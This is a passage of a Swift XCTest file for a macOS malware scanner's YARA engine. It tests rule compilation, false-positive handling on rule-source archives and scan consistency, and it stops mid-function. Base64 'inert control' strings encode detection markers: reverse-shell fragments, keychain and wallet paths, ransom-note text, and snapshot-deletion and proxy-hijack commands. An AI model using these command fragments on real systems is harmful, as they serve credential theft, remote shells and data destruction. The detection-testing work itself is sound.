// MARK: - Nick
// Copyright © 2026 Ehsan Azish — github.com/EhsanAzish80
// Licensed under AGPL-3.0. See LICENSE for details.

import CryptoKit
import Darwin
import XCTest
@testable import Nick

// MARK: - YARAEngineIntegrationTests

/// Integration tests for `YARAEngine` that exercise the full libyara scan pipeline.
///
/// These tests require the vendored `libyara-universal.a` to be linked and confirm
/// that:
/// - A rule can be compiled and run against a benign system binary with zero matches.
/// - A crafted file containing a known byte pattern produces exactly one match.
/// - A scan that exceeds the 10-second timeout throws `YARAError.scanTimeout`.
///
/// - Important: Tests write temporary `.yar` rule files and test-fixture files to
///              a temporary directory that is cleaned up in `tearDownWithError`.
final class YARAEngineIntegrationTests: XCTestCase {

    // MARK: - Setup / Teardown

    private var tmpDir: URL!
    private var rulesDir: URL!

    override func setUpWithError() throws {
        try super.setUpWithError()
        tmpDir = URL(fileURLWithPath: NSTemporaryDirectory())
            .appendingPathComponent("NickYARATests-\(UUID().uuidString)")
        rulesDir = tmpDir.appendingPathComponent("rules")
        try FileManager.default.createDirectory(at: rulesDir, withIntermediateDirectories: true)
    }

    override func tearDownWithError() throws {
        try FileManager.default.removeItem(at: tmpDir)
        try super.tearDownWithError()
    }

    // MARK: - Helpers

    func testLinkedLibraryReportsPinnedVersion() {
        XCTAssertEqual(YARAEngine.libraryVersion, "4.6.0")
    }

    func testCommonCryptoHashAndMathModulesRemainAvailable() async throws {
        let data = Data("Nick synthetic module coverage".utf8)
        let digest = SHA256.hash(data: data).map { String(format: "%02x", $0) }.joined()
        let source = """
        import "hash"
        import "math"
        import "macho"
        rule NativeModuleCoverage {
            condition:
                hash.sha256(0, filesize) == "\(digest)" and math.entropy(0, filesize) >= 0
        }
        """
        try source.write(to: rulesDir.appendingPathComponent("modules.yar"), atomically: true, encoding: .utf8)
        let file = tmpDir.appendingPathComponent("module-fixture")
        try data.write(to: file)
        let engine = try YARAEngine(rulesDirectory: rulesDir.path)
        let matches = try await engine.scanFile(at: file.path)
        XCTAssertEqual(matches.map(\.ruleName), ["NativeModuleCoverage"])
    }

    func testManualEntropyReadsOnlyTheFirstMiBAndHandlesShortFiles() throws {
        let url = tmpDir.appendingPathComponent("entropy-fixture")
        let limit = 1_048_576
        for length in [0, 2, limit, limit * 3] {
            var bytes = Data(repeating: 0, count: length)
            for index in stride(from: 1, to: min(length, limit), by: 2) {
                bytes[index] = 1
            }
            try bytes.write(to: url)
            let reader = try FileHandle(forReadingFrom: url)
            defer { try? reader.close() }
            XCTAssertEqual(try FileScanSummary.sampleEntropy(from: reader), length == 0 ? 0 : 1)
            XCTAssertEqual(try reader.offset(), UInt64(min(length, limit)))
        }
    }

    /// Writes a minimal YARA rule file to `rulesDir` and returns an initialised engine.
    private func makeEngine(rule: String, filename: String = "test.yar") throws -> YARAEngine {
        let ruleURL = rulesDir.appendingPathComponent(filename)
        try rule.write(to: ruleURL, atomically: true, encoding: .utf8)
        return try YARAEngine(rulesDirectory: rulesDir.path)
    }

    // Exact 5129 source archive, regenerated only in memory: never open the
    // installed extension's cached-bad source.tar or write another archive.
    private let keydnapNames = ["ESET_Keydnap_Downloader", "ESET_Keydnap_Backdoor"]

    private func keydnapSource() throws -> Data {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        let data = try Data(contentsOf: root.appendingPathComponent("Rules/families/eset.yar"))
        XCTAssertEqual(data.count, 3_524)
        XCTAssertEqual(SHA256.hash(data: data).map { String(format: "%02x", $0) }.joined(),
                       "0cfadb49a24ec99b60ab6c1928b208becc73792c301f4ca7953f9484cff5b0b2")
        return data
    }

    private func keydnapPayload() -> Data {
        // Inert marker bytes, never executed; keep test products free of the
        // matching plaintext, just as the credential heuristic fixtures do.
        Data(base64Encoded: "aWNsb3Vkc3luY2QAa2lsbGFsbCBUZXJtaW5hbABvcGVuICVzAGFwaS9vc3gvZ2V0X3Rhc2sAYXBpL29zeC9jbWRfZXhlY3V0ZWQA")!
    }

    private func keydnapPackedPayload() -> Data {
        Data(base64Encoded: "VGhpcyBmaWxlIGlzIHBhY2tlZCB3aXRoIHRoZSBVUFgAQVNTNwA=")!
    }

    private func assertKeydnap(_ matches: [YARAMatch], detected: Bool,
                               file: StaticString = #filePath, line: UInt = #line) {
        for name in keydnapNames {
            XCTAssertEqual(matches.contains { $0.ruleName == name }, detected, name, file: file, line: line)
        }
    }

    func testKeydnapExact5129ArchiveRetainsRawEvidenceButRejectsSelfMatch() throws {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        let process = Process()
        process.executableURL = URL(fileURLWithPath: "/usr/bin/git")
        process.arguments = ["-C", root.path, "archive", "--format=tar", "e1c054910dc462804ccd95966ebc4cc4a61236c5"]
        let pipe = Pipe(); process.standardOutput = pipe; process.standardError = Pipe()
        try process.run()
        let archive = pipe.fileHandleForReading.readDataToEndOfFile()
        process.waitUntilExit()
        XCTAssertEqual(process.terminationStatus, 0)
        XCTAssertEqual(SHA256.hash(data: archive).map { String(format: "%02x", $0) }.joined(),
                       "98bcc35f96d49b2692c3da5bb87f0a711e43910907bd5e6e81389ee9a4d8d4bc")
        let source = try keydnapSource()
        XCTAssertNotNil(archive.range(of: source))
        let engine = try makeEngine(rule: String(decoding: source, as: UTF8.self))
        assertKeydnap(try engine.scanDataBlocking(archive, reportingPath: "synthetic-source-archive"), detected: false)
        assertKeydnap(try engine.scanDataBlocking(source, reportingPath: "synthetic-source"), detected: false)
        var raw = String(decoding: source, as: UTF8.self)
        for name in keydnapNames { raw = raw.replacingOccurrences(of: name, with: name + "_raw") }
        let rawEngine = try makeEngine(rule: raw, filename: "raw-eset.yar")
        let rawMatches = try rawEngine.scanDataBlocking(archive, reportingPath: "synthetic-raw-evidence")
        for name in keydnapNames { XCTAssertTrue(rawMatches.contains { $0.ruleName == name + "_raw" }) }
    }

    func testKeydnapStandaloneAndMixedTarPayloadsRemainDetected() throws {
        let source = try keydnapSource(), payload = keydnapPayload()
        let engine = try makeEngine(rule: String(decoding: source, as: UTF8.self))
        func member(_ name: String, _ body: Data) -> Data {
            var header = Data(repeating: 0, count: 512)
            func field(_ offset: Int, _ width: Int, _ text: String) {
                let bytes = Data(text.utf8.prefix(width))
                header.replaceSubrange(offset..<(offset + bytes.count), with: bytes)
            }
            field(0,100,name); field(100,8,"0000644"); field(108,8,"0000000"); field(116,8,"0000000")
            field(124,12,String(format: "%011o",body.count)); field(136,12,"00000000000")
            header.replaceSubrange(148..<156, with: Data(repeating: 32,count: 8))
            field(156,1,"0"); field(257,6,"ustar"); field(263,2,"00")
            field(148,6,String(format: "%06o",header.reduce(0) { $0 + Int($1) })); header[154] = 0
            return header + body + Data(repeating: 0,count: (512 - body.count % 512) % 512)
        }
        let zeros = Data(repeating: 0,count: 1024)
        let benign = member("reference.txt",source) + zeros
        assertKeydnap(try engine.scanDataBlocking(benign, reportingPath: "synthetic-benign-tar"), detected: false)
        let mixed = member("reference.txt",source) + member("unrelated.bin",payload) + zeros
        let packedTar = member("reference.txt",source) + member("packed.bin",keydnapPackedPayload()) + zeros
        let packedMatches = try engine.scanDataBlocking(packedTar, reportingPath: "synthetic-packed-tar")
        XCTAssertTrue(packedMatches.contains { $0.ruleName == "ESET_Keydnap_Backdoor_Packer" })
        for bytes in [payload, source + payload, payload + source, source + payload + source, mixed,
                      source + (try issue168Source()) + payload] {
            assertKeydnap(try engine.scanDataBlocking(bytes, reportingPath: "synthetic-untrusted-name"), detected: true)
        }
    }

    func testKeydnapRecheckSurfacesPackedPayloadHiddenBySourceNegativePattern() throws {
        let source = try keydnapSource()
        let engine = try makeEngine(rule: String(decoding: source, as: UTF8.self))
        let payload = keydnapPackedPayload()
        let name = "ESET_Keydnap_Backdoor_Packer"
        let standalone = try engine.scanDataBlocking(payload, reportingPath: "synthetic-packed-markers")
        XCTAssertTrue(standalone.contains { $0.ruleName == name })
        let mixed = try engine.scanDataBlocking(source + payload, reportingPath: "synthetic-mixed-packed-markers")
        XCTAssertTrue(mixed.contains { $0.ruleName == name }, "Recheck must surface a genuine match hidden by source-only negative strings")
        assertKeydnap(mixed, detected: false)
        XCTAssertEqual(mixed.filter { $0.ruleName == name }.count, 1)
        let repeated = try engine.scanDataBlocking(source + keydnapPayload(), reportingPath: "synthetic-dedup")
        for rule in keydnapNames { XCTAssertEqual(repeated.filter { $0.ruleName == rule }.count, 1) }
        let credentialSource = try issue168Source()
        let combined = try makeEngine(rule: String(decoding: source + Data("\n".utf8) + credentialSource, as: UTF8.self))
        let deduplicated = try combined.scanDataBlocking(credentialSource + payload, reportingPath: "synthetic-existing-packed-verdict")
        XCTAssertEqual(deduplicated.filter { $0.ruleName == name }.count, 1)
        XCTAssertFalse(deduplicated.contains { $0.ruleName == "macos_stealer_credential_harvest" })
    }

    func testKeydnapUnknownSourceBoundsAndIndependentSignaturesFailClosed() throws {
        let source = try keydnapSource()
        let engine = try makeEngine(rule: String(decoding: source, as: UTF8.self) + "\n" + """
            rule independent_eset_source_signature {
                meta: class = "signature" severity = "HIGH"
                strings: $s = "Rule authorship and references are preserved"
                condition: $s
            }
            rule unrelated_zero_header_signature {
                meta: class = "signature" severity = "HIGH"
                condition: uint8(0) == 0
            }
            """)
        var modified = source; modified[0] = 32
        for bytes in [modified, Data(source.dropLast())] {
            assertKeydnap(try engine.scanDataBlocking(bytes, reportingPath: "synthetic-modified-source"), detected: true)
        }
        let known = try engine.scanDataBlocking(source, reportingPath: "synthetic-source")
        XCTAssertTrue(known.contains { $0.ruleName == "independent_eset_source_signature" })
        XCTAssertFalse(known.contains { $0.ruleName == "unrelated_zero_header_signature" }, "Masking must not invent evidence for unrelated rules")
        var copies = Data()
        for _ in 0...KnownYARASourceEvidence.maximumCopies { copies.append(source) }
        XCTAssertNil(KnownYARASourceEvidence.maskedCopy(copies))
        assertKeydnap(try engine.scanDataBlocking(copies, reportingPath: "synthetic-over-copy-limit"), detected: true)
        var oversized = Data(repeating: 0,count: KnownYARASourceEvidence.maximumBytes + 1)
        oversized.replaceSubrange(0..<source.count,with: source)
        XCTAssertNil(KnownYARASourceEvidence.maskedCopy(oversized))
        let marker = Data("// Nick bundled family signatures — https://github.com/eset/malware-ioc".utf8)
        var candidates = Data()
        for _ in 0...KnownYARASourceEvidence.maximumCandidates { candidates.append(marker) }
        candidates.append(source)
        XCTAssertNil(KnownYARASourceEvidence.maskedCopy(candidates))
    }

    func testKeydnapDescriptorAndMemoryScansAgreeWithoutPublishingFixtureFiles() throws {
        let source = try keydnapSource()
        let engine = try makeEngine(rule: String(decoding: source, as: UTF8.self))
        for bytes in [source, source + keydnapPayload(), source + keydnapPackedPayload()] {
            let path = tmpDir.appendingPathComponent(UUID().uuidString).path
            let fd = open(path, O_CREAT | O_EXCL | O_RDWR, 0o600)
            XCTAssertGreaterThanOrEqual(fd, 0)
            guard fd >= 0 else { throw CocoaError(.fileWriteUnknown) }
            let handle = FileHandle(fileDescriptor: fd, closeOnDealloc: true)
            defer { try? handle.close() }
            // Unlink while still empty, before writing inert marker content:
            // only this descriptor can see it, including during close events.
            guard unlink(path) == 0 else { throw CocoaError(.fileWriteUnknown) }
            try handle.write(contentsOf: bytes)
            try handle.seek(toOffset: 0)
            let disk = try engine.scanOpenedFile(handle, reportingPath: "synthetic-descriptor")
            let memory = try engine.scanDataBlocking(bytes, reportingPath: "synthetic-descriptor")
            XCTAssertEqual(disk, memory)
        }
    }

    // Issue #168: characterization before changing enforcement. These benign
    // bytes currently match; keep the archive in memory so installed Nick
    // cannot quarantine another on-disk copy during the test.
    func testIssue168KnownSourceArchiveRetainsRawEvidenceButAvoidsHeuristicFalsePositive() throws {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        let commit = "a5714480e56510918acb0d033e2f9da1e181946c"
        let process = Process()
        process.executableURL = URL(fileURLWithPath: "/usr/bin/git")
        process.arguments = ["-C", root.path, "archive", "--format=tar", commit]
        let output = Pipe()
        process.standardOutput = output
        process.standardError = Pipe()
        try process.run()
        let archive = output.fileHandleForReading.readDataToEndOfFile()
        process.waitUntilExit()
        XCTAssertEqual(process.terminationStatus, 0)
        let digest = SHA256.hash(data: archive).map { String(format: "%02x", $0) }.joined()
        XCTAssertEqual(digest, "6aa05384a0f5574f6c598ede5b96e5725582a22ebe27d84c78750cb3c75ad371")
        XCTAssertLessThan(archive.count, 64 * 1_024 * 1_024)

        let ruleSourceURL = root.appendingPathComponent("Rules/community/macos_stealers.yar")
        let ruleSource = try Data(contentsOf: ruleSourceURL)
        let sourceRange = try XCTUnwrap(archive.range(of: ruleSource))
        let engine = try makeEngine(rule: String(decoding: ruleSource, as: UTF8.self))
        let sourceMatches = try engine.scanDataBlocking(ruleSource, reportingPath: "synthetic-rule-source")
        let archiveMatches = try engine.scanDataBlocking(archive, reportingPath: "synthetic-in-memory-source-archive")
        let rule = "macos_stealer_credential_harvest"
        let rawName = "issue168_raw_heuristic"
        let rawEngine = try makeEngine(rule: String(decoding: ruleSource, as: UTF8.self)
            .replacingOccurrences(of: rule, with: rawName), filename: "raw.yar")
        let rawMatches = try rawEngine.scanDataBlocking(archive, reportingPath: "synthetic-raw-evidence")
        XCTAssertTrue(rawMatches.contains { $0.ruleName == rawName }, "Unmodified rule semantics still match the exact archive")
        XCTAssertFalse(sourceMatches.contains { $0.ruleName == rule })
        XCTAssertFalse(archiveMatches.contains { $0.ruleName == rule })
        print("Issue168 regression: exact archive SHA verified; rule source byte range \(sourceRange.lowerBound)..<\(sourceRange.upperBound); raw evidence retained, scoped heuristic corrected. No archive written.")
    }

    func testIssue221Exact5148ArchiveAndMixedContent() throws {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        let process = Process()
        process.executableURL = URL(fileURLWithPath: "/usr/bin/git")
        process.arguments = ["-C", root.path, "archive", "--format=tar", "95b3e66ab0e446dc0bdc8fe11d7b93b6e9b01dda"]
        let output = Pipe()
        process.standardOutput = output
        try process.run()
        let archive = output.fileHandleForReading.readDataToEndOfFile()
        process.waitUntilExit()
        XCTAssertEqual(process.terminationStatus, 0)
        XCTAssertEqual(archive.count, 17_029_120)
        XCTAssertEqual(SHA256.hash(data: archive).map { String(format: "%02x", $0) }.joined(),
                       "9b3d59fffaafb76bd9cd8fb133fe27dcf78bd2f9fb1f0a6a1ffed732a67dbf8a")
        let source = try issue168Source()
        let engine = try makeEngine(rule: String(decoding: source, as: UTF8.self))
        let name = "macos_stealer_credential_harvest"
        let raw = try makeEngine(rule: String(decoding: source, as: UTF8.self)
            .replacingOccurrences(of: name, with: "raw_issue221"), filename: "raw221.yar")
        XCTAssertTrue(try raw.scanDataBlocking(archive, reportingPath: "memory-only-raw").contains { $0.ruleName == "raw_issue221" })
        XCTAssertFalse(try engine.scanDataBlocking(archive, reportingPath: "memory-only-archive").contains { $0.ruleName == name })
        let bundled = try YARAEngine(rulesDirectory: root.appendingPathComponent("Rules").path)
        let bundledMatches = try bundled.scanDataBlocking(archive, reportingPath: "memory-only-all-rules")
        XCTAssertEqual(Set(bundledMatches.map(\.ruleName)), ["nick_email_office_macro_dropper", "macos_launchagent_install", "macos_browser_credential_theft"])
        XCTAssertFalse(bundledMatches.contains { YARAVerdictPolicy.isContextFreeThreat(ruleName: $0.ruleName, metadata: $0.metadata, tags: $0.tags) })
        print("Issue221 exact archive, bundled rules: " + bundledMatches.map(\.ruleName).joined(separator: ","))
        XCTAssertTrue(try engine.scanDataBlocking(archive + issue168Payload(), reportingPath: "memory-only-mixed").contains { $0.ruleName == name })
        // Positive marker controls for every corrected rule, reconstructed from
        // diagnostic match offsets. No sample, credential operation or command
        // executes. Every control must survive alone and beside the full archive.
        let controls: [(String, String)] = [
            ("macos_browser_extension_inject", "L0V4dGVuc2lvbnMvCm1hbmlmZXN0Lmpzb24KY29udGVudF9zY3JpcHRzCndlYl9hY2Nlc3NpYmxlX3Jlc291cmNlcw=="),
            ("macos_dns_hijack", "L2V0Yy9yZXNvbHYuY29uZgpTdGF0ZTovTmV0d29yay9HbG9iYWwvRE5TClNDRHluYW1pY1N0b3JlU2V0VmFsdWU="),
            ("macos_network_proxy_intercept", "a0NGTmV0d29ya1Byb3hpZXNIVFRQUwpuZXR3b3Jrc2V0dXAgLXNldHNlY3VyZXdlYnByb3h5ClNlY0NlcnRpZmljYXRlQWRkVG9LZXljaGFpbgphZGQtdHJ1c3RlZC1jZXJ0"),
            ("macos_reverse_shell", "L2Rldi90Y3AvCm5jIC1lIC9iaW4vCnNvY2F0IGV4ZWM6Cm1rZmlmbyAvdG1wLwovYmluL2Jhc2ggLWkKL2Jpbi9zaCAtaQovYmluL3pzaCAtaQowPiYxCnB0eS5zcGF3big="),
            ("macos_dylib_injection", "RFlMRF9JTlNFUlRfTElCUkFSSUVTCkRZTERfRk9SQ0VfRkxBVF9OQU1FU1BBQ0U="),
            ("macos_ransom_note", "SE9XX1RPX0RFQ1JZUFQKWU9VUl9GSUxFU19BUkVfRU5DUllQVEVECkRFQ1JZUFRfSU5TVFJVQ1RJT05TCllPVVJfREFUQV9JU19MT0NLRUQKYWxsIHlvdXIgZmlsZXMgaGF2ZSBiZWVuIGVuY3J5cHRlZA=="),
            ("macos_backup_deletion", "ZGVsZXRlTG9jYWxTbmFwc2hvdHMKdG11dGlsIGRlbGV0ZWxvY2Fsc25hcHNob3RzCnRtdXRpbCByZW1vdmVzbmFwc2hvdAp0bXV0aWwgZGlzYWJsZQ=="),
            ("macos_mass_file_rename", "LmxvY2tlZAouZW5jcnlwdGVkCkNDQ3J5cHQKU2VjS2V5RW5jcnlwdApFVlBfRW5jcnlwdEluaXQKUkVBRE1FX0RFQ1JZUFQKSE9XX1RPX0RFQ1JZUFQKZGVjcnlwdCB5b3VyIGZpbGVzCmJpdGNvaW4="),
            ("macos_shadow_copy_delete", "dnNzYWRtaW4gZGVsZXRlIHNoYWRvd3MKd21pYyBzaGFkb3djb3B5IGRlbGV0ZQ=="),
            ("macos_keychain_access", "U2VjS2V5Y2hhaW5GaW5kR2VuZXJpY1Bhc3N3b3JkClNlY0tleWNoYWluRmluZEludGVybmV0UGFzc3dvcmQKL0xpYnJhcnkvS2V5Y2hhaW5zCmxvZ2luLmtleWNoYWluLWRi"),
            ("macos_screenshot_capture", "Q0dXaW5kb3dMaXN0Q3JlYXRlSW1hZ2VGcm9tQXJyYXkKQ0dNYWluRGlzcGxheUlECmtDR1dpbmRvd0ltYWdlQm91bmRzSWdub3JlRnJhbWluZw=="),
            ("macos_icloud_token_theft", "Y29tLmFwcGxlLmFjY291bnQuQXBwbGVBY2NvdW50CmNvbS5hcHBsZS5iaXJkCk1NQ1NBdXRoVG9rZW4="),
            ("macos_stealer_password_prompt", "ZGlzcGxheSBkaWFsb2cKd2l0aCBoaWRkZW4gYW5zd2VyCmRzY2wgLiBhdXRob25seQpkc2NsIC4gLWF1dGhvbmx5CmRzY2wgL0xvY2FsL0RlZmF1bHQgLWF1dGhvbmx5"),
            ("macos_stealer_credential_harvest", "d2l0aCBoaWRkZW4gYW5zd2VyCmRzY2wgLiBhdXRob25seQotYXV0aG9ubHkKQXBwbGljYXRpb24gU3VwcG9ydC9FeG9kdXMKRWxlY3RydW0vd2FsbGV0cwpDb2lub21pCm5rYmloZmJlb2dhZWFvZWhsZWZua29kYmVmZ3Bna25uClRlbGVncmFtIERlc2t0b3AvdGRhdGEKTm90ZVN0b3JlLnNxbGl0ZQpsb2dpbi5rZXljaGFpbi1kYgpDb29raWVzLmJpbmFyeWNvb2tpZXMKYXRvbWljL0xvY2FsIFN0b3JhZ2UKTGVkZ2VyIExpdmUKZGl0dG8gLWMgLWsgLS1zZXF1ZXN0ZXJSc3JjCmN1cmwgLVggUE9TVA=="),
            ("ESET_Keydnap_Downloader", "aWNsb3Vkc3luY2QKa2lsbGFsbCBUZXJtaW5hbApvcGVuICVz"),
            ("ESET_Keydnap_Backdoor", "YXBpL29zeC9nZXRfdGFzawphcGkvb3N4L2NtZF9leGVjdXRlZApMb2FkZXItCnUyUkxoaCshTEdkOXA4IVp0dUtjTgpjb20uYXBwbGUuaUNsb3VkLnN5bmMuZGFlbW9u"),
            ("SIGNATURE_BASE_APT_Equation_Group_Op_Triangulation_Triangledb_Implant_Jun23_1", "dW5tdW5nZUhleFN0cmluZwpDUlB3ckluZm8KQ1JDb25maWcKQ1JYQ29uZmlndXJlREJTZXJ2ZXI="),
            ("SIGNATURE_BASE_MAL_RANSOM_LNX_Macos_Lockbit_Apr23_1", "cmVzdG9yZS1teS1maWxlcy50eHQKbnR1c2VyLmRhdC5sb2cKYm9vdHNlY3QuYmFrCmF1dG9ydW4uaW5mCmxvY2tiaXQ="),
            ("SIGNATURE_BASE_MAL_RANSOM_Lockbit_Locker_LOG_Apr23_1", "IGlzIGVuY3J5cHRlZC4gQ2hlY2tzdW0gYWZ0ZXIgZW5jcnlwdGlvbiAKfn5+fn5IYXJkd2FyZX5+fn4KWytdIEFkZCBkaXJlY3RvcnkgdG8gZW5jcnlwdDoKXVsrXSBMYXVuY2ggcGFyYW1ldGVyczog"),
            ("SIGNATURE_BASE_MAL_RANSOM_Lockbit_Forensicartifacts_Apr23_1", "L3RtcC9sb2NrZXIubG9nCkV4ZWN1dGFibGU9TG9ja0JpdC9sb2NrZXJf"),
            ("SIGNATURE_BASE_OSX_Backdoor_Bella", "c3VicHJvY2VzcwpzdWJwcm9jZXNzCnN1YnByb2Nlc3MKc3VicHJvY2VzcwpzdWJwcm9jZXNzCnN1YnByb2Nlc3MKc3VicHJvY2VzcwpzdWJwcm9jZXNzCmltcG9ydCBzeXMKaW1wb3J0IHN5cwppbXBvcnQgc3lzCmltcG9ydCBzeXMKaW1wb3J0IHN5cwppbXBvcnQgc3lzCmltcG9ydCBzeXMKaW1wb3J0IHN5cwpzaHV0aWwKc2h1dGlsCnNodXRpbApzaHV0aWwKc2h1dGlsCnNodXRpbApzaHV0aWwKc2h1dGlsCmNyZWF0ZV9iZWxsYV9oZWxwZXJzCmlzX3RoZXJlX1NVSURfc2hlbGwKQkVMTEEgSVMgTk9XIFJVTk5JTkcKU0VMRUNUICogRlJPTSBiZWxsYSBXSEVSRSBpZAppbmplY3RfcGF5bG9hZHMKY2hlY2tfaWZfcGF5bG9hZHMKdXBkYXRlREIKYXBwbGVJRFBoaXNoSGVscAphcHBsZUlEUGhpc2gKaVR1bmVz"),
            ("SIGNATURE_BASE_OSX_Backdoor_Evilosx", "aW1wb3J0IGJhc2U2NApiNjRkZWNvZGUKRXZpbE9TWApnZXRfbGF1bmNoX2FnZW50X2RpcmVjdG9yeQpBSFlBYVFCc0FFOEFVd0JZQQpBR1VBZEFCZkFHd0FZUUIxQUc0QVl3Qm9BRjhBWVFCbkFHVUFiZ0IwQUY4QVpBQnBBSElBWlFCakFIUUFid0J5QUhrQQ=="),
            ("SEKOIA_Downloader_Mac_Rustbucket_Swiftloader", "L1VzZXJzL2dob3N0L0Rlc2t0b3AvRWRvbmVWaWV3ZXIvRWRvbmVWaWV3ZXIvCkVkb25lVmlld2VyQXBwLnN3aWZ0"),
            ("VOLEXITY_Apt_Malware_Macos_Reloadext_Installer", "L0N1c3RvbVBsdWcxbi8KQ2hyb21lIE5PVCBpbnN0YWxsZWQuCi1mIGZvcmNlIGtpbGwgQ2hyb21lCi8qfSAmJmNwIC1yZiAkew=="),
            ("VOLEXITY_Apt_Malware_Macos_Gimmick", "aHR0cDovL2NnaTEuYXBuaWMubmV0L2NnaS1iaW4vbXktaXAucGhwIC0tY29ubmVjdC10aW1lb3V0IDEwIC1tIDIwCmJhc2VfanNvbgpkb3duX2pzb24KdXBsb2FkX2pzb24KdGVybWluX2pzb24KcmVxdWVzdF9qc29uCm9ubGluZV9qc29uCndvcmtfanNvbgpiYXNoX3BpZDogJWQsIEZEU19DSElMRDogJWQsIEZEU19QQVJFTlQ6ICVkCnBpZCAlZCBpcyBkZWFkCmV4aXQgd2l0aCBjb2RlICVkCnJlY3Ygc2lnbmFsICVkClJlYWRDbWRRdWV1ZQpyZWFkX2NtZF9zZXJ2ZXJfdGltZXIKZW5hYmxlUHJveHlzCnJlc3VsdF9ibG9jawpjcmVhdGVEaXJMb2NrCnByb3h5TG9jawpjcmVhdGVEaXJUbXBJdGVtCmRvd2ZpbGVMb2NrCmRvd25GaWxlVG1wSXRlbQpmaWxlUGF0aFRtcEl0ZW0KdXBsb2FkSXRlbXMKZG93bkl0ZW1zCmZhaWxVcGxvYWRJdGVtcwpmYWlsRG93bkl0ZW1zCmRvd25sb2FkQ21kcwp1cGxvYWRGaWxlcwpiYXNoIGNhbGxiYWNrLi4uLg=="),
            ("VOLEXITY_Apt_Malware_Macos_Vpnclient_Cc_Oct23", "bmV0d29ya3NldHVwIC1zZXRzb2Nrc2ZpcmV3YWxscHJveHlzdGF0ZSB3aS1maSBvZmYKbmV0d29ya3NldHVwIC1zZXRzb2Nrc2ZpcmV3YWxscHJveHkgd2ktZmkgX19fc2VydmVyQWRkX19fIF9fX3BvcnROdW1fX187IG5ldHdvcmtzZXR1cCAtc2V0c29ja3NmaXJld2FsbHByb3h5c3RhdGUgd2ktZmkgb24KTmV3IGZpbGUgaW1wb3J0ZWQgc3VjY2Vzc2Z1bGx5LgpFcnJvciBpbiBpbXBvcnRpbmcgdGhlIEZpbGUu"),
            ("VOLEXITY_Apt_Malware_Any_Macma_A", "Y3VybCAtbyAlcyBodHRwOi8vY2dpMS5hcG5pYy5uZXQvY2dpLWJpbi9teS1pcC5waHAKW0ZTVCVkXTogV2h5VXNlckNhbmNlbCBVTktOT1c6ICVkCltGU1QlZF06IHdhaXQgQzIgcHJlcGFyZSByZWFkeSBUSU1FT1VULCBmZDogJWQKW0ZTVCVkXTogd2FpdCBDMiBhY2sgZmlsZSBjb250ZW50IFRJTUVPVVQsIGZkOiAlZApbRlNUJWRdOiBUSU1FUl9DSEVDS19DQU5DRUwgV2h5VXNlckNhbmNlbCBVTktOT1c6ICVkCltGU1QlZF06IGVuY3J5cHQgZmlsZSBpbmZvIGtleT0lcywgY3JjIHYxPTB4JXAsIHYyPTB4JXAKYXV0byBiYmJiYmFhZW5kOiVkIHBhdGggJXMKMGtleWJvYXJkUmVjaXJkZXJTdG9wdgpjdXJsIGJlZ2luLi4uCmN1cmwgb3ZlciEKa0FnZW50IGZhaWwKcHV0ICEhISEKdnJldCEhISEhISAlZApzYXZlIFNldHRpbmcgU3VjY2VzcwpTdGFydCBGaWxlc3lzdGUgU2VhcmNoLgouL1NlYXJjaEZpbGVUb29sCnB1dCB1bmtub3cgZXhjZXB0aW9uIGluIE1vbml0b3JRdWV1ZQouL25ldGNmZzIuaW5pCi5raWxsY2hlY2tlcl8KLi9wYXJhbS5pbmk="),
        ]
        for (rule, encoded) in controls {
            let payload = try XCTUnwrap(Data(base64Encoded: encoded))
            XCTAssertTrue(try bundled.scanDataBlocking(payload, reportingPath: "inert-positive-control").contains { $0.ruleName == rule }, rule)
            // Insert before the verified EOF padding, as a real tar member.
            XCTAssertTrue(archive[17_026_560...].allSatisfy { $0 == 0 })
            let mixed = Data(archive.prefix(17_026_560)) + sourceControlTarMember(payload) + Data(repeating: 0, count: 1024)
            XCTAssertTrue(try bundled.scanDataBlocking(mixed, reportingPath: "inert-mixed-control").contains { $0.ruleName == rule }, rule)
        }


        // Unlink while empty, before writing any signature-bearing bytes. The
        // installed extension cannot encounter another named source archive.
        let scratch = ProcessInfo.processInfo.environment["NICK_TEST_SCRATCH"].map { URL(fileURLWithPath: $0) } ?? tmpDir!
        let path = scratch.appendingPathComponent("empty-descriptor-" + UUID().uuidString)
        XCTAssertTrue(FileManager.default.createFile(atPath: path.path, contents: nil))
        let handle = try FileHandle(forUpdating: path)
        defer { try? handle.close() }
        try FileManager.default.removeItem(at: path)
        try handle.write(contentsOf: archive)
        XCTAssertEqual(Set(try bundled.scanOpenedFile(handle, reportingPath: "unlinked-archive").map(\.ruleName)), Set(bundledMatches.map(\.ruleName)))
        try handle.seekToEnd()
        try handle.write(contentsOf: issue168Payload())
        XCTAssertTrue(try engine.scanOpenedFile(handle, reportingPath: "unlinked-mixed").contains { $0.ruleName == name })
    }

    func testNewSourceProofDoesNotTrustRuleNameNamespaceOrMetadata() throws {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        let source = try Data(contentsOf: root.appendingPathComponent("Rules/families/neo23x0.yar"))
        // Same name and filename as a pinned source, but different compiled
        // bytes. Its independent finding must remain, even inside known source.
        let fake = try makeEngine(rule: """
            rule SIGNATURE_BASE_OSX_Backdoor_Bella {
                meta: class = "signature" severity = "HIGH"
                      logic_hash = "c2fa72072decd850698fbaaa9c2a6687cdf64e6bac068ff52a97963053db4339"
                strings: $s = "signature-base"
                condition: $s
            }
            """, filename: "neo23x0.yar")
        XCTAssertTrue(try fake.scanDataBlocking(source, reportingPath: "memory-only-independent-rule")
            .contains { $0.ruleName == "SIGNATURE_BASE_OSX_Backdoor_Bella" })
    }

    func testPinnedSourceSnapshotsAndModifiedContentFailClosed() throws {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        let paths = ["community/macos_stealers.yar", "community/macos_ransomware.yar",
                     "community/macos_adware.yar", "community/macos_backdoors.yar",
                     "families/eset.yar", "families/neo23x0.yar", "families/sekoia_io.yar", "families/volexity.yar"]
        let bundled = try YARAEngine(rulesDirectory: root.appendingPathComponent("Rules").path)
        let scratch = ProcessInfo.processInfo.environment["NICK_TEST_SCRATCH"].map { URL(fileURLWithPath: $0) } ?? tmpDir!
        let path = scratch.appendingPathComponent("empty-proof-" + UUID().uuidString)
        XCTAssertTrue(FileManager.default.createFile(atPath: path.path, contents: nil))
